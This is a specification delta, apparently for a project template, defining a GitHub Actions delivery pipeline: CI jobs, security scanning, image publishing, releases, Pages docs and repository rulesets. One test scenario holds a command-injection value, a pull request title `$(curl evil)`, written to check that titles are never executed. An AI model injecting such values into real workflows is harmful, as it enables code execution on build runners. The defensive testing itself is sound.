# Spec Delta: delivery-pipeline

## Purpose

Defines how a change travels from a pull request to a scanned, published image, a versioned release
and published API docs. It also defines the repository rules and automation that keep that path safe
without manual steps.

## ADDED Requirements

### Requirement: CI runs on pull requests, merge groups and main
The `CI` workflow SHALL run on `pull_request`, `merge_group`, `push` to `main` and
`workflow_dispatch`. A newer run for the same pull request SHALL cancel an older one. Runs on `main`
SHALL never be cancelled.

#### Scenario: Superseded PR run
- **WHEN** a contributor pushes twice to the same pull request in quick succession
- **THEN** the first CI run is cancelled and the second completes

#### Scenario: Main runs queue
- **WHEN** two pull requests merge to `main` one minute apart
- **THEN** both `main` runs complete

#### Scenario: Concurrency settings checked
- **WHEN** the contract tests read `.github/workflows/CI.yml`
- **THEN** its `concurrency.group` keys pull requests by number and `main` runs by commit SHA, and `cancel-in-progress` is true only for `pull_request` events

### Requirement: CI is a thin orchestrator over just recipes
The `CI` workflow SHALL have these jobs:
- `Validate`, which runs `just check`;
- `Build`, which runs `just build-image`, `just test-image` and `just save-image`;
- `Security`, which calls the shared security workflow;
- `Publish` and `Docs`, which run on `main` only.

#### Scenario: Reproducing CI locally
- **WHEN** a contributor runs `just check` and `just build-image test-image` locally on a green commit
- **THEN** they run the same commands, with the same outcome, as the `Validate` and `Build` jobs

### Requirement: CI steps are single recipe calls
In `CI.yml`, steps other than checkout, toolchain setup, artefact transfer, registry login,
attestation and Pages actions SHALL be single `just` invocations, optionally appending their output
to `$GITHUB_OUTPUT` or `$GITHUB_STEP_SUMMARY`. Values such as the image reference SHALL reach recipes
through step `env:` blocks, never through shell code in `run:`.

#### Scenario: Shell logic added to CI
- **WHEN** a `run:` step in `CI.yml` contains anything other than one `just` invocation and an optional append to `$GITHUB_OUTPUT` or `$GITHUB_STEP_SUMMARY`
- **THEN** the contract tests fail and name the job and step

### Requirement: Shared security gate
The `Security` job SHALL call `u-ways/oss-security-workflows/.github/workflows/security.yml`, pinned by
full commit SHA with a version comment, and pass it the image built by `Build`. The check
`Security / Result` SHALL be required by the default-branch ruleset. Until the shared workflow has a
release, the comment MAY name `main` together with the issue that tracks re-pinning.

#### Scenario: Vulnerable dependency
- **WHEN** a pull request adds a dependency with a finding at or above the security workflow's default gate
- **THEN** `Security / Result` fails and the pull request cannot be merged

#### Scenario: Pinned reference
- **WHEN** the contract tests read `.github/workflows/CI.yml`
- **THEN** the security workflow reference ends in `@<40-hex SHA>` followed by either a `# v…` comment or a `# main` comment that links a tracking issue

### Requirement: Least-privilege workflows
Every workflow SHALL default to no token permissions and grant each job only the scopes it needs.
In addition:
- checkouts SHALL set `persist-credentials: false`;
- third-party actions SHALL be pinned by SHA;
- values from the event payload SHALL reach `run:` steps only through `env:`;
- recipes SHALL interpolate their parameters only as shell-quoted values.

#### Scenario: Script injection attempt
- **WHEN** a pull request title contains `$(curl evil)` and the PR title check runs
- **THEN** the title reaches `just check-commit-message` through an environment variable, the recipe passes it on as a quoted string, and nothing in it is executed

### Requirement: Job runners and time limits
Every workflow job that declares steps SHALL set `timeout-minutes` and run on `ubuntu-26.04`, except
the onboarding check, which runs on the platforms it exists to test. A job that calls a reusable
workflow SHALL set only `permissions` and the called workflow's inputs, because GitHub does not allow
`runs-on` or `timeout-minutes` there.

#### Scenario: Reusable workflow job
- **WHEN** the contract tests check the `Security` job, which calls a reusable workflow
- **THEN** they require its `permissions` and do not require `runs-on` or `timeout-minutes`

### Requirement: Build once, publish from main only
On a push to `main`, after `Validate`, `Build` and `Security` succeed, `Publish` SHALL push to GHCR
the exact image that `Build` produced and tested, identified by image ID. Pull request, merge group
and fork runs, including pushes to a fork's `main`, SHALL never push images or deploy docs.

#### Scenario: Image identity preserved
- **WHEN** `Publish` runs on `main`
- **THEN** the image ID it pushes equals the image ID that `Build` reported, and nothing is rebuilt

#### Scenario: Pull request run
- **WHEN** CI runs for a pull request
- **THEN** no image is pushed to any registry and the `Publish` and `Docs` jobs are skipped

#### Scenario: Push to a fork's main
- **WHEN** someone pushes to `main` of a fork of a generated repository
- **THEN** the `Publish` and `Docs` jobs are skipped

### Requirement: Provenance attestation where GitHub supports it
In a public repository, `Publish` SHALL record a build provenance attestation for the pushed digest.
In a private or internal repository it SHALL skip the attestation with a notice, because GitHub
offers artefact attestations there only on enterprise plans.

#### Scenario: Public repository
- **WHEN** `Publish` runs on `main` of a public repository
- **THEN** `gh attestation verify` succeeds for the pushed digest

#### Scenario: Private repository
- **WHEN** `Publish` runs on `main` of a private repository
- **THEN** the image is pushed, no attestation step runs, and the job writes a notice and succeeds

### Requirement: Version tag tracks the unreleased version
`Publish` SHALL tag the pushed image with the full git SHA. It SHALL also tag it with the value of
`.project-version`, unless the git tag `v<.project-version>` already exists. In that case it SHALL
skip the version tag and write a notice asking for a version bump.

#### Scenario: Version already released
- **WHEN** `.project-version` is `1.2.0`, the tag `v1.2.0` exists and a commit lands on `main`
- **THEN** only the SHA tag is pushed and the job summary asks for `.project-version` to be bumped

### Requirement: Version tag never overwrites a release
`Publish` SHALL look the release tag up through the GitHub API with the job token, so the check works
without fetched tags and in private repositories. After pushing the version tag it SHALL look the
release tag up again. If the release tag appeared in the meantime, it SHALL point the version tag
back at the image of the tagged commit.

#### Scenario: Release tag pushed while publishing
- **WHEN** the tag `v1.2.0` is created after `Publish` checked for it but before `Publish` pushed `:1.2.0`
- **THEN** `Publish` re-points `:1.2.0` to the image of the commit that `v1.2.0` names, and writes a notice

### Requirement: Releases promote an existing image
Pushing a tag matching `v<major>.<minor>.<patch>` SHALL run the `Release` workflow without
rebuilding. The workflow SHALL log in to the registry first, so that private packages can be read.
It SHALL then verify that the tag equals `v` + `.project-version` at the tagged commit, that the
commit is reachable from `main`, and that `ghcr.io/<owner>/<repo>:<sha>` exists. It SHALL then add the
`<major>.<minor>.<patch>` tag to that digest and create a GitHub Release.

#### Scenario: Successful release
- **WHEN** the owner pushes `v1.0.0` on a `main` commit whose `.project-version` is `1.0.0` and whose image was published
- **THEN** `ghcr.io/<owner>/<repo>:1.0.0` has the same digest as the commit's SHA tag, and a GitHub Release `v1.0.0` exists

#### Scenario: Tag does not match the version file
- **WHEN** the owner pushes `v1.1.0` on a commit whose `.project-version` is `1.0.1`
- **THEN** the workflow fails before any registry or release change

#### Scenario: Commit not on main
- **WHEN** the owner pushes a version tag on a commit that is not reachable from `main`
- **THEN** the workflow fails before any registry or release change

#### Scenario: Private package
- **WHEN** the owner pushes `v1.0.0` in a repository whose GHCR package is private
- **THEN** the image check succeeds with the job's registry login and the release completes

### Requirement: Release notes link the deployable artefacts
Each GitHub Release SHALL begin with a `Deployment` section that links the image by digest and the
published API docs. GitHub's generated notes SHALL follow, grouped by `.github/release.yml` into
`⬆️ Dependency Updates` (label `dependencies`) and then `🔧 Changed` (everything else).

#### Scenario: Release body
- **WHEN** release `v1.0.0` is created
- **THEN** its body starts with a `## Deployment` section holding `ghcr.io/<owner>/<repo>@sha256:` and the Pages URL

### Requirement: API docs published to GitHub Pages
On a push to `main`, the `Docs` job SHALL render a static API reference from the committed
`docs/api/openapi.json` and deploy it with `actions/deploy-pages`, but only when the repository's
Pages source is GitHub Actions. Otherwise it SHALL skip the deployment, write a notice explaining how
to enable Pages, and succeed.

#### Scenario: Pages enabled
- **WHEN** a commit lands on `main` in a repository whose Pages source is GitHub Actions
- **THEN** the Pages site serves an HTML reference and `openapi.json` for that commit

#### Scenario: Pages not enabled yet
- **WHEN** a commit lands on `main` in a newly generated repository without Pages
- **THEN** the `Docs` job succeeds with a notice and no deployment is attempted

### Requirement: Test and coverage reports are visible
`Validate` SHALL write the unit coverage total to the job summary through `just show-coverage`.
Whether the tests pass or fail, it SHALL upload `build/reports/` as an artefact and expose the
coverage percentage as a job output.

#### Scenario: Failing tests still report
- **WHEN** a unit test fails in `Validate`
- **THEN** the job fails and the `test-reports` artefact still holds the JUnit and coverage files

### Requirement: Conventional pull request titles
A `PR Title` workflow SHALL validate the title of every pull request when it is opened, edited,
synchronised or reopened, using the same rule as `just check-commit-message`. The title becomes the
squash commit subject.

#### Scenario: Title fixed after failure
- **WHEN** a pull request titled `Update stuff` is renamed to `chore: update stuff`
- **THEN** the `PR Title` check re-runs and passes

### Requirement: Automated dependency updates
`.github/dependabot.yml` SHALL schedule weekly version updates for the `uv`, `docker`,
`docker-compose` and `github-actions` ecosystems. Minor and patch updates SHALL be grouped per
ecosystem, labelled `dependencies` and given Conventional Commit prefixes. Version updates SHALL have
a cooldown of at least three days.

#### Scenario: Grouped weekly update
- **WHEN** two Python dependencies publish patch releases in the same week
- **THEN** Dependabot opens one pull request, labelled `dependencies`, whose title starts with `build(deps):`

### Requirement: Contribution workflow files
The repository SHALL provide:
- `.github/CODEOWNERS`, whose default `*` rule starts with one code owner (the owner, or the
  creating user when the owner is an organisation); later ownership changes may replace that rule's
  owners;
- `.github/PULL_REQUEST_TEMPLATE.md`, with `What 💡`, `Why 🤔`, `How 📖` and `Test 🧪` sections and a two-item checklist;
- issue forms for bugs and feature requests, with blank issues disabled;
- a `SECURITY.md` that directs reporters to private vulnerability reporting.

#### Scenario: New pull request
- **WHEN** a contributor opens a pull request in the GitHub UI
- **THEN** the description is pre-filled with the four sections and the checklist

### Requirement: Rulesets kept as code
Each ruleset SHALL live in `.github/rulesets/<name>.json` as a GitHub REST payload whose name starts
with `Managed: `. The default-branch ruleset SHALL block deletion and force pushes and SHALL require:
- linear history and signed commits;
- a pull request with 0 approvals, squash-only merges and resolved threads;
- the strict status checks `Validate`, `Build`, `Security / Result` and `PR Title`.

#### Scenario: Ruleset files checked
- **WHEN** the contract tests read `.github/rulesets/`
- **THEN** every file's `name` starts with `Managed: ` and the default-branch ruleset requires exactly the four checks above

### Requirement: Changes reach main only through pull requests
The default-branch ruleset's only bypass actor SHALL be the repository admin role, in pull-request
mode, so that even the owner changes `main` only through pull requests.

#### Scenario: Direct push rejected
- **WHEN** anyone, including the owner, pushes a commit directly to `main`
- **THEN** GitHub rejects the push

### Requirement: Only the owner creates release tags
A `Managed: Release Tag Creation` ruleset SHALL cover tags matching `v*` and block their creation,
with the repository admin role as the only bypass actor, in always mode.

#### Scenario: Release tag creation restricted
- **WHEN** the contract tests read `.github/rulesets/release-tag-creation.json`
- **THEN** it targets `refs/tags/v*` with the `creation` rule, and its only bypass actor is the admin role in `always` mode, so a contributor without that role cannot push a release tag

### Requirement: Release tags are immutable
A `Managed: Release Tags Immutable` ruleset SHALL cover tags matching `v*` and block their update and
deletion, with no bypass actors, so that nobody, the owner included, can move or delete a published
release tag. A mistaken release is fixed by releasing a new version.

#### Scenario: Moving a release tag
- **WHEN** anyone, including the owner, force-pushes an existing `v1.0.0` tag to a different commit
- **THEN** GitHub rejects the update

### Requirement: Rulesets are applied idempotently
`just apply-rulesets` SHALL create or update each file's ruleset by name, using the caller's `gh`
login. Rulesets whose names lack the `Managed: ` prefix SHALL be left untouched. Running it twice
SHALL make no further changes. It SHALL decide whether a ruleset is unchanged by comparing only the
keys that the file sets, so fields and defaults that GitHub adds do not count as drift.

#### Scenario: Re-apply
- **WHEN** `just apply-rulesets` runs twice against the same repository
- **THEN** the second run reports every ruleset as unchanged and the repository still has exactly one `Managed: Default Branch` ruleset

#### Scenario: Server-side fields ignored
- **WHEN** GitHub's copy of a ruleset carries `id`, `node_id`, `_links`, `current_user_can_bypass` and default rule parameters that the file omits
- **THEN** the comparison reports the ruleset as unchanged

### Requirement: Repository settings applied from code
`just configure-repository` SHALL apply the repository settings idempotently, then apply the
rulesets. The settings are:
- Pages built by GitHub Actions;
- a read-only default workflow token;
- squash-only merges, with the head branch deleted on merge;
- secret scanning and push protection;
- private vulnerability reporting;
- Dependabot security updates.

Settings that the visibility or plan does not support SHALL be skipped with a printed reason.

#### Scenario: Settings drift corrected
- **WHEN** merge commits were re-enabled by hand and the owner runs `just configure-repository`
- **THEN** merge commits are disabled again and the recipe reports the change

#### Scenario: Private repository on a free plan
- **WHEN** the owner runs `just configure-repository` on a private repository without the paid security features
- **THEN** the recipe skips secret scanning, push protection, private vulnerability reporting and Pages, prints why for each, applies everything else and exits 0
